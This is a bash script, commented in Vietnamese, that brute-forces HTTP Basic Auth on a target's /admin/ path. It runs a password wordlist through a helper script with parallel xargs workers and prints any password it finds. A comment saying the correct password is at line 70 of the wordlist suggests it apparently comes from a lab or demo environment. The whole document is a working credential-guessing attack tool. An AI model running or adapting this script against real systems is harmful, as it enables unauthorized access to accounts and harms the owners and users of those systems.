#!/usr/bin/env bash
# Brute force đăng nhập web (HTTP Basic Auth trên /admin/). Mật khẩu đúng của "webadmin" ở dòng 70 của wordlist.
# Tham số: <target> <user> <giới hạn giây>
set -u
TARGET=${1:-web1}; LOGIN=${2:-webadmin}; LIMIT=${3:-60}; WORKERS=${WORKERS:-4}
URLPATH=${URLPATH:-/admin/}
WORDLIST=/opt/attack/wordlists/passwords.txt
EN=${EN:-0}
export TARGET LOGIN URLPATH FOUND=/tmp/http-bf-found EN
if [ "$EN" = 1 ]; then echo "[*] $(date +%T) HTTP brute force ${LOGIN} @ http://${TARGET}${URLPATH} ($(wc -l < "$WORDLIST") passwords, ${WORKERS} threads, up to ${LIMIT}s)"
else echo "[*] $(date +%T) HTTP brute force ${LOGIN} @ http://${TARGET}${URLPATH} ($(wc -l < "$WORDLIST") mật khẩu, ${WORKERS} luồng, tối đa ${LIMIT}s)"; fi
rm -f "$FOUND"
nl -ba -w1 -s' ' "$WORDLIST" | timeout "$LIMIT" xargs -P "$WORKERS" -L1 /opt/attack/http-try.sh
rc=${PIPESTATUS[1]}
pkill -KILL -x xargs 2>/dev/null; pkill -KILL -x curl 2>/dev/null || true
if [ "$EN" = 1 ]; then
  if [ -e "$FOUND" ]; then echo "[+] RESULT: password of ${LOGIN} is '$(cat "$FOUND")'"
  elif [ "$rc" = 124 ]; then echo "[!] $(date +%T) ${LIMIT}s elapsed, password not found."
  else echo "[!] Whole wordlist tried, password not found."; fi
else
  if [ -e "$FOUND" ]; then echo "[+] KẾT QUẢ: mật khẩu của ${LOGIN} là '$(cat "$FOUND")'"
  elif [ "$rc" = 124 ]; then echo "[!] $(date +%T) Hết ${LIMIT}s, không tìm được mật khẩu."
  else echo "[!] Đã thử hết wordlist, không tìm được mật khẩu."; fi
fi
exit 0
